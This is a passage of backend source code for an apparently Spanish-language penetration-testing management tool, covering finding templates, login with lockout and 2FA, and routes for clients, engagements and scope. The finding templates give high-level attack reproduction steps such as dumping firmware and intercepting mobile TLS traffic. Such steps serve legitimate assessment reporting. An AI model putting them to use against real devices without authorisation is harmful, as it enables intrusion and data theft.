        desc:"El dispositivo permite extraer el firmware mediante interfaces de depuración (UART/JTAG) o dumpeo de la flash, y el firmware no está cifrado. Esto expone secretos hardcodeados (claves, credenciales, certificados) y la lógica de la aplicación.",
        steps:"1. Abrir el dispositivo e identificar puertos UART/JTAG o el chip de flash.\n2. Volcar el firmware (lectura de flash SPI o consola UART).\n3. Extraer el sistema de archivos con binwalk.\n4. Buscar secretos: claves, certificados, credenciales, endpoints hardcodeados.",
        rec:"Cifrar el firmware y habilitar secure boot con verificación de firma. Deshabilitar o proteger las interfaces de depuración (fusibles JTAG/UART) en producción. No almacenar secretos en el firmware; usar un secure element/TPM. Cifrar los datos sensibles en reposo."},
      { title:"Almacenamiento inseguro de datos (Mobile)", category:"Mobile", severity:"high", cwe_id:"CWE-312", cwe_name:"Cleartext Storage of Sensitive Information", owasp:"OWASP Mobile M9: Insecure Data Storage", cvss:"CVSS:3.1/AV:P/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N", score:6.8,
        desc:"La aplicación móvil almacena datos sensibles (tokens de sesión, credenciales, PII) en texto plano en el dispositivo (SharedPreferences, SQLite, archivos, logs). Un atacante con acceso físico o con un dispositivo rooteado/con jailbreak puede leerlos.",
        steps:"1. Instalar la app en un dispositivo/emulador rooteado o con jailbreak.\n2. Usar la app e inspeccionar el almacenamiento: /data/data/<paquete>/ (Android), sandbox de la app (iOS).\n3. Revisar SharedPreferences, bases SQLite, cachés y logs.\n4. Confirmar tokens/credenciales en texto plano.",
        rec:"No almacenar secretos en el dispositivo salvo que sea imprescindible. Usar el Keystore de Android / Keychain de iOS. Cifrar las bases locales (SQLCipher). No escribir datos sensibles en logs. allowBackup=false / exclusión de iCloud."},
      { title:"Falta de Certificate Pinning (Mobile)", category:"Mobile", severity:"medium", cwe_id:"CWE-295", cwe_name:"Improper Certificate Validation", owasp:"OWASP Mobile M5: Insecure Communication", cvss:"CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N", score:6.8,
        desc:"La aplicación móvil no fija (pinning) el certificado o la clave pública del servidor, por lo que confía en cualquier CA del almacén del sistema. Un atacante que instale una CA en el dispositivo puede interceptar y modificar el tráfico TLS.",
        steps:"1. Instalar una CA propia en el dispositivo y configurar un proxy (Burp/mitmproxy).\n2. Interceptar el tráfico de la app: si se ve en claro, no hay pinning.\n3. Probar bypass de detección de proxy si existe.\n4. Modificar respuestas para demostrar el impacto.",
        rec:"Implementar certificate/public-key pinning contra el certificado del backend (Network Security Config en Android, ATS + pinning en iOS). Rotar los pines con backup. Validar la cadena y el hostname. Detectar entornos comprometidos (root/jailbreak) para datos críticos."},
    ];
    let sembrados = 0;
    for(const t of tpls) {
      const existe = await qRow("SELECT id FROM finding_templates WHERE title=? AND is_builtin=1", [t.title]);
      if (existe) continue;
      await qRun(
        `INSERT INTO finding_templates (id,title,category,severity,description,steps_to_reproduce,recommendation,cwe_id,cwe_name,owasp_category,cvss_vector_31,cvss_score_31,is_builtin)
         VALUES (?,?,?,?,?,?,?,?,?,?,?,?,1)`,
        [uuidv4(), t.title, t.category, t.severity, t.desc, t.steps, t.rec, t.cwe_id, t.cwe_name, t.owasp, t.cvss, t.score]
      );
      sembrados++;
    }
    if (sembrados) console.log(`[GUNGNIR] Finding templates sembrados: ${sembrados}.`);
  }

  // Seed settings por defecto
  const settingsDefaults = [
    ['report_org_name',    ''],
    ['report_org_email',   ''],
    ['report_org_website', ''],
    ['report_disclaimer',  'Este informe contiene información sensible. Su distribución está restringida al equipo autorizado del cliente.'],
  ];
  for (const [k, v] of settingsDefaults) {
    await qRun("INSERT IGNORE INTO settings (`key`, `value`) VALUES (?,?)", [k, v]);
  }

  // Admin por defecto
  const existing = await qRow("SELECT id FROM users WHERE username='admin'");
  // 🔴 U-11: era admin/admin123 y nada obligaba a cambiarla. Ahora la inicial sale de
  // ADMIN_PASSWORD_INICIAL o es aleatoria (se muestra una sola vez en el log), y el primer ingreso
  // exige cambiarla. Las cuentas que ya existen no se tocan.
  if (!existing) {
    const desdeEnv = process.env.ADMIN_PASSWORD_INICIAL;
    const inicial = desdeEnv || require("crypto").randomBytes(12).toString("base64url");
    const hash = await bcrypt.hash(inicial, 12);
    await qRun(
      "INSERT INTO users (id,username,email,full_name,password_hash,role,must_change_password) VALUES (?,?,?,?,?,?,1)",
      [uuidv4(), "admin", "", "Administrador", hash, "admin"]
    );
    console.log(desdeEnv
      ? "[GUNGNIR] Usuario admin creado con la contraseña de ADMIN_PASSWORD_INICIAL. El primer ingreso obliga a cambiarla."
      : `[GUNGNIR] Usuario admin creado. Contraseña inicial (se muestra una sola vez): ${inicial} . El primer ingreso obliga a cambiarla.`);
  }

  // Audit log trim: keep max 5000 rows to prevent unbounded table growth
  setInterval(async () => {
    try {
      const count = await qRow("SELECT COUNT(*) AS c FROM audit_logs");
      if (count && count.c > 5000) {
        await qRun(
          "DELETE FROM audit_logs WHERE id NOT IN (SELECT id FROM (SELECT id FROM audit_logs ORDER BY created_at DESC LIMIT 5000) t)"
        );
      }
    } catch(e) { /* trim failure is non-fatal */ }
  }, 60 * 60 * 1000); // run hourly

  // Inventario único de activos (por cliente) y seguimiento continuo de vulnerabilidades. Van al
  // final: cuelgan de `clients`. Las mismas tablas que Gungnir Pro, para pasar a Pro sin migrar nada.
  try {
    await inventarioCommunity.prepararEsquema({ qRows, qRun });
    await vulnerabilidades.crearTablasCompletas({ qRows, qRun });
  } catch (e) { console.error("[GUNGNIR] Inventario y vulnerabilidades: no se pudieron crear las tablas:", e.message); }

  // Tablas del asistente (sesiones, mensajes, acciones de IA).
  try { await asistente.prepararEsquema(); }
  catch (e) { console.error("[GUNGNIR] Asistente: no se pudieron crear las tablas:", e.message); }

  console.log("[GUNGNIR] DB inicializada correctamente.");
}

// ── Helpers fases ─────────────────────────────────────────────────────────────
const PHASES_ORDER = ['planning','recon','scanning','exploitation','post_exploitation','reporting'];

async function ensurePhases(engagementId) {
  for (const pt of PHASES_ORDER) {
    const ex = await qRow("SELECT id FROM phases WHERE engagement_id=? AND phase_type=?", [engagementId, pt]);
    if (!ex) await qRun("INSERT INTO phases (id,engagement_id,phase_type) VALUES (?,?,?)", [uuidv4(), engagementId, pt]);
  }
}

// ═══════════════════════════════════════════════════════════════════════════════
// RUTAS
// ═══════════════════════════════════════════════════════════════════════════════

// ── Health ────────────────────────────────────────────────────────────────────
const APP_VERSION = require("./package.json").version;
app.get("/api/health", (_, res) => res.json({ ok: true, system: "Gungnir", version: APP_VERSION }));

// ── AUTH ──────────────────────────────────────────────────────────────────────
app.post("/api/auth/login", loginLimiter, async (req, res) => {
  const { username, password, totp_token } = req.body;
  if (!username || !password) return res.status(400).json({ error: "Faltan campos" });

  const user = await qRow("SELECT * FROM users WHERE username=? AND is_active=1", [username]);
  if (!user) return res.status(401).json({ error: "Credenciales incorrectas" });

  if (user.locked_until && new Date(user.locked_until) > new Date()) {
    return res.status(429).json({ error: "Cuenta bloqueada temporalmente. Intentá más tarde." });
  }

  const ok = await bcrypt.compare(password, user.password_hash);
  if (!ok) {
    const attempts = user.failed_attempts + 1;
    const locked = attempts >= 5 ? new Date(Date.now() + 15*60*1000).toISOString().slice(0,19).replace("T"," ") : null;
    await qRun("UPDATE users SET failed_attempts=?, locked_until=? WHERE id=?", [attempts, locked, user.id]);
    return res.status(401).json({ error: "Credenciales incorrectas" });
  }

  let r2fa = null;
  if (user.totp_enabled) {
    if (!totp_token) return res.status(200).json({ requires_totp: true });
    // Un solo uso: se rechaza un codigo cuyo paso de 30 s ya se consumio (pasoMinimo = ultimo + 1).
    r2fa = totpCanonico.verificarPaso(user.totp_secret, totp_token, { pasoMinimo: (user.totp_ultimo_paso || 0) + 1 });
    if (!r2fa.ok) {
      // Count TOTP failure toward lockout to prevent brute-force after password is known
      const attempts = user.failed_attempts + 1;
      const locked = attempts >= 5 ? new Date(Date.now() + 15*60*1000).toISOString().slice(0,19).replace("T"," ") : null;
      await qRun("UPDATE users SET failed_attempts=?, locked_until=? WHERE id=?", [attempts, locked, user.id]);
      return res.status(401).json({ error: "Código 2FA incorrecto" });
    }
  }

  await qRun("UPDATE users SET failed_attempts=0, locked_until=NULL, last_login=NOW() WHERE id=?", [user.id]);
  if (r2fa) await qRun("UPDATE users SET totp_ultimo_paso=? WHERE id=?", [r2fa.paso, user.id]);
  const loginAction = user.totp_enabled ? "login_2fa" : "login";
  const loginDetail = user.totp_enabled ? `Login 2FA desde ${req.ip}` : `Login desde ${req.ip}`;
  auditLog(user.id, user.username, loginAction, "users", user.id, loginDetail, req.ip);

  const token = jwt.sign({ id: user.id, role: user.role, tv: user.token_version }, JWT_SECRET, { expiresIn: "12h" });
  res.json({
    token,
    user: { id: user.id, username: user.username, email: user.email, full_name: user.full_name, role: user.role, totp_enabled: !!user.totp_enabled, must_change_password: !!user.must_change_password }
  });
});

app.get("/api/auth/me", auth(), async (req, res) => {
  const user = await qRow("SELECT id,username,email,full_name,role,totp_enabled,last_login,theme,must_change_password FROM users WHERE id=?", [req.user.id]);
  res.json(user ? { ...user, must_change_password: !!user.must_change_password } : user);
});

// Preferencia de tema del usuario (dark/light/system), persistida en la DB.
app.get("/api/auth/theme", auth(), async (req, res) => {
  const row = await qRow("SELECT theme FROM users WHERE id=?", [req.user.id]);
  res.json({ theme: row?.theme || "system" });
});

app.put("/api/auth/theme", auth(), async (req, res) => {
  const theme = String(req.body?.theme || "").toLowerCase();
  if (!["dark", "light", "system"].includes(theme)) return res.status(400).json({ error: "Tema inválido" });
  await qRun("UPDATE users SET theme=? WHERE id=?", [theme, req.user.id]);
  res.json({ ok: true, theme });
});

app.post("/api/auth/change-password", auth(), async (req, res) => {
  const { current_password, new_password } = req.body || {};
  if (typeof current_password !== "string" || !current_password) return res.status(400).json({ error: "La contraseña actual es requerida" });
  const user = await qRow("SELECT * FROM users WHERE id=?", [req.user.id]);
  if (!await bcrypt.compare(current_password, user.password_hash)) return res.status(400).json({ error: "Contraseña actual incorrecta" });
  const err = validatePassword(new_password);
  if (err) return res.status(400).json({ error: err });
  if (new_password === current_password) return res.status(400).json({ error: "La nueva contraseña tiene que ser distinta de la actual" });
  const hash = await bcrypt.hash(new_password, 12);
  await qRun("UPDATE users SET password_hash=?, must_change_password=0, token_version=token_version+1 WHERE id=?", [hash, req.user.id]);
  auditLog(req.user.id, req.user.username, "change_password", "users", req.user.id, null, req.ip);
  res.json({ ok: true });
});

// ── DASHBOARD ─────────────────────────────────────────────────────────────────
app.get("/api/dashboard", auth(), async (req, res) => {
  // Ejecutar todas las queries en paralelo para minimizar latencia
  const [
    [[ counters ]],
    severity_breakdown,
    findings_by_status,
    engagements_by_status,
    recent_logs,
    recent_engagements,
  ] = await Promise.all([
    db.execute(`SELECT
      (SELECT COUNT(*) FROM engagements) AS total_engagements,
      (SELECT COUNT(*) FROM engagements WHERE status='in_progress') AS active_engagements,
      (SELECT COUNT(*) FROM clients) AS total_clients,
      (SELECT COUNT(*) FROM findings) AS total_findings,
      (SELECT COUNT(*) FROM findings WHERE severity='critical' AND status='open') AS critical_open,
      (SELECT COUNT(*) FROM findings WHERE severity='high' AND status='open') AS high_open`),
    qRows(`SELECT severity, COUNT(*) AS count FROM findings WHERE status='open' GROUP BY severity ORDER BY FIELD(severity,'critical','high','medium','low','info')`),
    qRows(`SELECT status, COUNT(*) AS count FROM findings GROUP BY status`),
    qRows(`SELECT status, COUNT(*) AS count FROM engagements GROUP BY status`),
    qRows(`SELECT ol.logged_at, ol.tool, ol.target, ol.command, e.title AS engagement_title
           FROM operation_logs ol
           JOIN engagements e ON e.id=ol.engagement_id
           ORDER BY ol.logged_at DESC LIMIT 5`),
    qRows(`SELECT e.id, e.title, c.name AS client_name, e.status, e.type, e.current_phase, e.updated_at
           FROM engagements e JOIN clients c ON c.id=e.client_id
           ORDER BY e.updated_at DESC LIMIT 8`),
  ]);

  res.json({
    ...counters,
    recent_engagements,
    severity_breakdown,
    findings_by_status,
    engagements_by_status,
    recent_logs,
  });
});

// ── CLIENTES ──────────────────────────────────────────────────────────────────

app.get("/api/clientes", auth(), async (req, res) => {
  const rows = await qRows(
    `SELECT c.id, c.name, c.industry, c.contact_name, c.contact_email, c.created_at,
       (SELECT COUNT(*) FROM engagements e WHERE e.client_id=c.id) AS total_engagements,
       (SELECT COUNT(*) FROM engagements e WHERE e.client_id=c.id AND e.status='in_progress') AS active_engagements
     FROM clients c ORDER BY c.name`
  );
  res.json(rows);
});

app.get("/api/clientes/:id", auth(), async (req, res) => {
  const c = await qRow("SELECT * FROM clients WHERE id=?", [req.params.id]);
  if (!c) return res.status(404).json({ error: "No encontrado" });
  c.engagements = await qRows(
    "SELECT id,title,type,status,current_phase,start_date,end_date,updated_at FROM engagements WHERE client_id=? ORDER BY updated_at DESC",
    [req.params.id]
  );
  res.json(c);
});

app.post("/api/clientes", auth(["admin","auditor"]), async (req, res) => {
  const { name, industry, size, country, contact_name, contact_email, contact_phone, exec_contact_name, exec_contact_email, notes } = req.body;
  if (!name) return res.status(400).json({ error: "El nombre es requerido" });
  const id = uuidv4();
  await qRun(
    "INSERT INTO clients (id,name,industry,size,country,contact_name,contact_email,contact_phone,exec_contact_name,exec_contact_email,notes,created_by) VALUES (?,?,?,?,?,?,?,?,?,?,?,?)",
    [id, name, industry||null, size||null, country||null, contact_name||null, contact_email||null, contact_phone||null, exec_contact_name||null, exec_contact_email||null, notes||null, req.user.id]
  );
  const created = await qRow("SELECT * FROM clients WHERE id=?", [id]);
  res.status(201).json(created);
});

app.put("/api/clientes/:id", auth(["admin","auditor"]), async (req, res) => {
  const { name, industry, size, country, contact_name, contact_email, contact_phone, exec_contact_name, exec_contact_email, notes, nda_signed } = req.body;
  const c = await qRow("SELECT id FROM clients WHERE id=?", [req.params.id]);
  if (!c) return res.status(404).json({ error: "No encontrado" });
  await qRun(
    "UPDATE clients SET name=?,industry=?,size=?,country=?,contact_name=?,contact_email=?,contact_phone=?,exec_contact_name=?,exec_contact_email=?,notes=?,nda_signed=? WHERE id=?",
    [name, industry||null, size||null, country||null, contact_name||null, contact_email||null, contact_phone||null, exec_contact_name||null, exec_contact_email||null, notes||null, nda_signed?1:0, req.params.id]
  );
  res.json(await qRow("SELECT * FROM clients WHERE id=?", [req.params.id]));
});

app.delete("/api/clientes/:id", auth(["admin"]), async (req, res) => {
  const c = await qRow("SELECT id FROM clients WHERE id=?", [req.params.id]);
  if (!c) return res.status(404).json({ error: "No encontrado" });
  // Verificar que no tenga engagements activos
  const active = await qRow(
    "SELECT id FROM engagements WHERE client_id=? AND status NOT IN ('completed','cancelled') LIMIT 1",
    [req.params.id]
  );
  if (active) return res.status(409).json({ error: "El cliente tiene engagements activos. Cerrá o cancelalos primero." });
  await qRun("DELETE FROM clients WHERE id=?", [req.params.id]);
  res.json({ ok: true });
});

// ── ENGAGEMENTS ───────────────────────────────────────────────────────────────
app.get("/api/engagements", auth(), async (req, res) => {
  const rows = await qRows(
    `SELECT e.id, e.title, e.codename, c.name AS client_name, e.type, e.methodology, e.status,
       e.current_phase, e.start_date, e.end_date, e.updated_at,
       (SELECT COUNT(*) FROM findings f WHERE f.engagement_id=e.id) AS findings_count,
       (SELECT COUNT(*) FROM findings f WHERE f.engagement_id=e.id AND f.severity='critical' AND f.status='open') AS critical_count,
       u.full_name AS lead_name
     FROM engagements e
     JOIN clients c ON c.id=e.client_id
     LEFT JOIN users u ON u.id=e.lead_id
     ORDER BY e.updated_at DESC`
  );
  res.json(rows);
});

app.get("/api/engagements/:id", auth(), async (req, res) => {
  const eng = await qRow(
    `SELECT e.*, c.name AS client_name, u.full_name AS lead_name
     FROM engagements e
     JOIN clients c ON c.id=e.client_id
     LEFT JOIN users u ON u.id=e.lead_id
     WHERE e.id=?`,
    [req.params.id]
  );
  if (!eng) return res.status(404).json({ error: "No encontrado" });

  // Fases con conteos
  const phases = await qRows(
    `SELECT p.*,
       (SELECT COUNT(*) FROM operation_logs l WHERE l.engagement_id=p.engagement_id AND l.phase_type=p.phase_type) AS logs_count,
       (SELECT COUNT(*) FROM findings f WHERE f.engagement_id=p.engagement_id AND f.phase_type=p.phase_type) AS findings_count
     FROM phases p WHERE p.engagement_id=? ORDER BY FIELD(p.phase_type,'planning','recon','scanning','exploitation','post_exploitation','reporting')`,
    [req.params.id]
  );
  eng.phases = phases;

  // Scope
  const scope = await qRows("SELECT * FROM scope_items WHERE engagement_id=? ORDER BY in_scope DESC, value", [req.params.id]);
  eng.scope_in  = scope.filter(s => s.in_scope).map(s => s.value);
  eng.scope_out = scope.filter(s => !s.in_scope).map(s => s.value);
  eng.scope_items = scope;

  res.json(eng);
});

app.post("/api/engagements", auth(["admin","auditor"]), async (req, res) => {
  const { client_id, title, codename, type, methodology, mode, start_date, end_date, lead_id, notes } = req.body;
  if (!client_id || !title) return res.status(400).json({ error: "client_id y title son requeridos" });
  const client = await qRow("SELECT id FROM clients WHERE id=?", [client_id]);
  if (!client) return res.status(404).json({ error: "Cliente no encontrado" });
  const id = uuidv4();
  const engMode = mode === 'custom' ? 'custom' : 'pentesting';
  await qRun(
    "INSERT INTO engagements (id,client_id,title,codename,type,methodology,mode,lead_id,start_date,end_date,notes,status,current_phase,created_by) VALUES (?,?,?,?,?,?,?,?,?,?,?,'planned','planning',?)",
    [id, client_id, title, codename||null, type||'web_app', methodology||'ptes', engMode, lead_id||req.user.id, start_date||null, end_date||null, notes||null, req.user.id]
  );
  if (engMode === 'pentesting') {
    await ensurePhases(id);
    await qRun("UPDATE phases SET status='in_progress', started_at=NOW() WHERE engagement_id=? AND phase_type='planning'", [id]);
  }
  res.status(201).json(await qRow("SELECT e.*,c.name AS client_name FROM engagements e JOIN clients c ON c.id=e.client_id WHERE e.id=?", [id]));
});

app.put("/api/engagements/:id", auth(["admin","auditor"]), async (req, res) => {
  const eng = await qRow("SELECT id, status FROM engagements WHERE id=?", [req.params.id]);
  if (!eng) return res.status(404).json({ error: "No encontrado" });
  const { title, codename, type, methodology, status, start_date, end_date, lead_id, rules_of_engagement, emergency_contacts, notes } = req.body;
  await qRun(
    "UPDATE engagements SET title=?,codename=?,type=?,methodology=?,status=?,start_date=?,end_date=?,lead_id=?,rules_of_engagement=?,emergency_contacts=?,notes=? WHERE id=?",
    [
      title,
      codename||null,
      type||null,
      methodology||null,
      status||eng.status,          // preserva el status actual si no se envía
      start_date||null,
      end_date||null,
      lead_id||null,
      rules_of_engagement||null,
      emergency_contacts ? JSON.stringify(emergency_contacts) : null,
      notes||null,
      req.params.id,
    ]
  );
  res.json(await qRow("SELECT e.*,c.name AS client_name FROM engagements e JOIN clients c ON c.id=e.client_id WHERE e.id=?", [req.params.id]));
});

// Renombrar engagement (solo título)
app.patch("/api/engagements/:id/title", auth(["admin","auditor"]), async (req, res) => {
  const { title } = req.body;
  if (!title?.trim()) return res.status(400).json({ error: "El título no puede estar vacío" });
  const eng = await qRow("SELECT id FROM engagements WHERE id=?", [req.params.id]);
  if (!eng) return res.status(404).json({ error: "No encontrado" });
  await qRun("UPDATE engagements SET title=? WHERE id=?", [title.trim(), req.params.id]);
  res.json({ ok: true, title: title.trim() });
});

// Cambiar fase activa
app.put("/api/engagements/:id/phase", auth(ESCRIBEN), async (req, res) => {
  const { phase } = req.body;
  if (!PHASES_ORDER.includes(phase)) return res.status(400).json({ error: "Fase inválida" });
  const eng = await qRow("SELECT id FROM engagements WHERE id=?", [req.params.id]);
  if (!eng) return res.status(404).json({ error: "No encontrado" });

  // Solo pasar a 'in_progress' si el engagement aún no fue entregado/archivado
  await qRun(
    "UPDATE engagements SET current_phase=?, status=IF(status IN ('planned'), 'in_progress', status) WHERE id=?",
    [phase, req.params.id]
  );
  // Solo marcar la fase como 'in_progress' si NO estaba ya completada
  await qRun(
    "UPDATE phases SET status=IF(status='completed', 'completed', 'in_progress'), started_at=COALESCE(started_at, NOW()) WHERE engagement_id=? AND phase_type=?",
    [req.params.id, phase]
  );
  res.json({ ok: true, current_phase: phase });
});

// PUT /api/engagements/:id/phases/:phase/status - marcar fase como completed/in_progress/not_started
app.put("/api/engagements/:id/phases/:phase/status", auth(ESCRIBEN), async (req, res) => {
  const { status } = req.body;
  if (!['not_started','in_progress','completed'].includes(status)) return res.status(400).json({ error: "Status inválido" });
  if (!PHASES_ORDER.includes(req.params.phase)) return res.status(400).json({ error: "Fase inválida" });
  await qRun(
    `UPDATE phases SET status=?,
      started_at = CASE WHEN ? IN ('in_progress','completed') THEN COALESCE(started_at, NOW()) ELSE started_at END,
      completed_at = CASE WHEN ?='completed' THEN NOW() ELSE NULL END
     WHERE engagement_id=? AND phase_type=?`,
    [status, status, status, req.params.id, req.params.phase]
  );
  // Auto-actualizar status del engagement según estado de fases
  const allPhases = await qRows("SELECT status FROM phases WHERE engagement_id=?", [req.params.id]);
  if (allPhases.length === 6 && allPhases.every(p => p.status === 'completed')) {
    await qRun(
      "UPDATE engagements SET status='delivered' WHERE id=? AND status IN ('in_progress','reporting','qa')",
      [req.params.id]
    );
  } else if (allPhases.some(p => p.status === 'in_progress' || p.status === 'completed')) {
    await qRun(
      "UPDATE engagements SET status='in_progress' WHERE id=? AND status='planned'",
      [req.params.id]
    );
  }
  res.json({ ok: true, status });
});

// ── SCOPE ─────────────────────────────────────────────────────────────────────
// ── Scope helpers ─────────────────────────────────────────────────────────────
function parsePortsFromNotes(notes) {
  if (!notes) return [];
  const ports  = [];
  const seen   = new Set();
  const SKIP   = new Set(['open','closed','filtered','unfiltered','tcp','udp','sctp']);
  const re = /(?<![\/\.\d])(\d{1,5})\/(tcp|udp|sctp|[a-z][a-z0-9\-]{1,20})\b/gi;
  let m;
  while ((m = re.exec(notes)) !== null) {
    const port = parseInt(m[1]);
    if (!port || port < 1 || port > 65535) continue;
    const rawProto = m[2].toLowerCase();
    const proto    = ['tcp','udp','sctp'].includes(rawProto) ? rawProto : 'tcp';
    const protoSvc = !['tcp','udp','sctp'].includes(rawProto) ? rawProto : null;
    const rest     = notes.slice(m.index + m[0].length);
    const svcPat1  = rest.match(/^[:\s]+open\s+([A-Za-z][A-Za-z0-9_\-\/]{1,30})/i);
    const svcPat2  = !svcPat1 && rest.match(/^[:\s]+([A-Za-z][A-Za-z0-9_\-\/]{1,30})/i);
    const rawSvc   = (svcPat1 ? svcPat1[1] : (svcPat2 ? svcPat2[1] : null));
    const service  = (rawSvc && !SKIP.has(rawSvc.toLowerCase())) ? rawSvc : protoSvc;
    const key = `${port}/${proto}`;
    if (!seen.has(key)) { seen.add(key); ports.push({ port, proto, service: service || null }); }
  }
  return ports;
}

function inferOsFromText(text) {
  if (!text) return null;
  const t = text.toLowerCase();
  if (t.includes('parrot'))                                      return 'parrot';
  if (t.includes('kali'))                                        return 'kali';
  if (t.includes('ubuntu'))                                      return 'ubuntu';
  if (t.includes('debian'))                                      return 'debian';
  if (t.includes('windows server') || /windows\s+20\d\d/.test(t)) return 'windowsserver';
  if (t.includes('windows'))                                     return 'windows';
  if (t.includes('macos') || t.includes('mac os'))              return 'macos';
  if (t.includes('linux'))                                       return 'linux';
  return null;
}

function normalizeTarget(val) {
  if (!val) return null;
  const m = val.match(/^(\d{1,3}(?:\.\d{1,3}){3})(?::\d+)?$/);
  return m ? m[1] : val;
}

function isValidScopeTarget(val) {
  if (!val || val.length > 512) return false;
  if (/^\d{1,3}(?:\.\d{1,3}){3}(?::\d+)?$/.test(val)) return true;
  if (/^\d{1,3}(?:\.\d{1,3}){3}\/\d{1,2}$/.test(val)) return true;
  if (/^https?:\/\/[^\s]+/.test(val)) return true;
  if (/^[a-zA-Z0-9][a-zA-Z0-9\-\.]+\.[a-zA-Z]{2,}$/.test(val)) return true;
  return false;
}

// Parse structured scanning command: "Puerto: 80 | Servicio: Apache | Versión: 2.4.49"
function parseScanCommand(cmd) {
  if (!cmd) return null;
  const result = {};
  for (const part of cmd.split('|')) {
    const ci = part.indexOf(':');
    if (ci < 0) continue;
    const key = part.slice(0, ci).trim().toLowerCase()
      .normalize('NFD').replace(/[\u0300-\u036f]/g, '');
    const val = part.slice(ci + 1).trim();
    if (key === 'puerto') result.port = parseInt(val) || null;
    else if (key === 'servicio') result.service = val || null;
    else if (key === 'version') result.version = val || null;
    else if (key === 'cve') result.cve = val || null;
  }
  return Object.keys(result).length ? result : null;
}

function parseScopeItem(s) {
  if (!s) return s;
  return { ...s, ports: s.ports ? (typeof s.ports === 'string' ? JSON.parse(s.ports) : s.ports) : [] };
}

// ── SCOPE ─────────────────────────────────────────────────────────────────────
app.get("/api/engagements/:id/scope", auth(), async (req, res) => {
  const rows = await qRows("SELECT * FROM scope_items WHERE engagement_id=? ORDER BY in_scope DESC, value", [req.params.id]);
  res.json(rows.map(parseScopeItem));
});

app.post("/api/engagements/:id/scope", auth(ESCRIBEN), async (req, res) => {
  const { type, value, in_scope, notes, os_type, ports, pwned } = req.body;
  if (!value) return res.status(400).json({ error: "value es requerido" });
  const sid = uuidv4();
  await qRun(
    "INSERT INTO scope_items (id,engagement_id,type,value,in_scope,notes,os_type,ports,pwned) VALUES (?,?,?,?,?,?,?,?,?)",
    [sid, req.params.id, type||'domain', value, in_scope!==false?1:0, notes||null,
     os_type||null, ports ? JSON.stringify(ports) : null, pwned ? 1 : 0]
  );
  res.status(201).json(parseScopeItem(await qRow("SELECT * FROM scope_items WHERE id=?", [sid])));
});

app.patch("/api/engagements/:id/scope/:sid", auth(ESCRIBEN), async (req, res) => {
  const item = await qRow("SELECT id FROM scope_items WHERE id=? AND engagement_id=?", [req.params.sid, req.params.id]);
  if (!item) return res.status(404).json({ error: "No encontrado" });
  const { os_type, pwned, ports, vuln_summary } = req.body;
  const updates = {};
  if (os_type      !== undefined) updates.os_type      = os_type || null;
  if (pwned        !== undefined) updates.pwned         = pwned ? 1 : 0;
  if (ports        !== undefined) updates.ports         = ports ? JSON.stringify(ports) : null;
  if (vuln_summary !== undefined) updates.vuln_summary  = vuln_summary || null;
  const keys = Object.keys(updates);
  if (keys.length) {
    const setClause = keys.map(k => `${k}=?`).join(', ');
    await qRun(`UPDATE scope_items SET ${setClause} WHERE id=?`, [...keys.map(k => updates[k]), req.params.sid]);
  }
  res.json(parseScopeItem(await qRow("SELECT * FROM scope_items WHERE id=?", [req.params.sid])));
});

app.delete("/api/engagements/:id/scope/:sid", auth(ESCRIBEN), async (req, res) => {
  await qRun("DELETE FROM scope_items WHERE id=? AND engagement_id=?", [req.params.sid, req.params.id]);
  res.json({ ok: true });
});

// ── Sync Scope from phase logs ────────────────────────────────────────────────
app.post("/api/engagements/:id/scope/sync-from-phases", auth(ESCRIBEN), async (req, res) => {
  const eid = req.params.id;
  try {
    const [logs, existingScope] = await Promise.all([
      qRows("SELECT target, phase_type, command, notes, outcome FROM operation_logs WHERE engagement_id=? ORDER BY logged_at", [eid]),
      qRows("SELECT id, value, type, ports, os_type, pwned FROM scope_items WHERE engagement_id=?", [eid]),
    ]);
    const scopeByValue = new Map();
    for (const s of existingScope) {
      scopeByValue.set(s.value, s);
      const norm = normalizeTarget(s.value);
      if (norm && norm !== s.value) scopeByValue.set(norm, s);
    }
    const targetPortsMap = new Map();
    const targetTypes    = new Map();
    const ownedTargets   = new Set();
    for (const log of logs) {
      if (!log.target) continue;
      const normalized = normalizeTarget(log.target);
      if (!normalized) continue;
      if (!isValidScopeTarget(normalized)) continue;
      if (!targetTypes.has(normalized)) {
        let type = 'ip';
        if (/^https?:\/\//i.test(normalized)) type = 'url';
        else if (/^[a-zA-Z]/.test(normalized) && !/^\d/.test(normalized)) type = 'domain';
        targetTypes.set(normalized, type);
      }
      const ports = parsePortsFromNotes(log.notes);
      if (!targetPortsMap.has(normalized)) targetPortsMap.set(normalized, new Map());
      const portMap = targetPortsMap.get(normalized);
      for (const p of ports) {
        const key = `${p.port}/${p.proto}`;
        if (!portMap.has(key)) portMap.set(key, p);
      }
      if (log.phase_type === 'exploitation' && log.outcome === 'success') {
        ownedTargets.add(normalized);
      }
    }
    let created = 0, updated = 0;
    for (const [targetVal, portMap] of targetPortsMap) {
      const ports   = [...portMap.values()];
      const type    = targetTypes.get(targetVal) || 'ip';
      const isPwned = ownedTargets.has(targetVal) ? 1 : 0;
      const relevantNotes = logs.filter(l => normalizeTarget(l.target) === targetVal).map(l => l.notes || '').join(' ');
      const inferredOs    = inferOsFromText(relevantNotes);
      const existing = scopeByValue.get(targetVal);
      if (!existing) {
        const sid = uuidv4();
        await qRun(
          "INSERT INTO scope_items (id,engagement_id,type,value,in_scope,ports,pwned,os_type) VALUES (?,?,?,?,1,?,?,?)",
          [sid, eid, type, targetVal, ports.length ? JSON.stringify(ports) : null, isPwned, inferredOs || null]
        );
        created++;
      } else {
        const existPorts = existing.ports ? (typeof existing.ports === 'string' ? JSON.parse(existing.ports) : existing.ports) : [];
        const merged = [...existPorts];
        let changed = false;
        for (const p of ports) {
          if (!merged.find(ep => ep.port === p.port)) { merged.push(p); changed = true; }
        }
        const upd = {};
        if (changed) upd.ports = JSON.stringify(merged);
        if (!existing.pwned && isPwned) upd.pwned = 1;
        if (inferredOs && (!existing.os_type || existing.os_type === 'other')) upd.os_type = inferredOs;
        if (Object.keys(upd).length) {
          const setClause = Object.keys(upd).map(k => `${k}=?`).join(', ');
          await qRun(`UPDATE scope_items SET ${setClause} WHERE id=?`, [...Object.values(upd), existing.id]);
          updated++;
        }
      }
    }
    for (const [targetVal, type] of targetTypes) {
      if (targetPortsMap.has(targetVal)) continue;
      if (scopeByValue.has(targetVal)) continue;
      const isPwned = ownedTargets.has(targetVal) ? 1 : 0;
      const sid = uuidv4();
      await qRun(
        "INSERT INTO scope_items (id,engagement_id,type,value,in_scope,pwned) VALUES (?,?,?,?,1,?)",
        [sid, eid, type, targetVal, isPwned]
      );
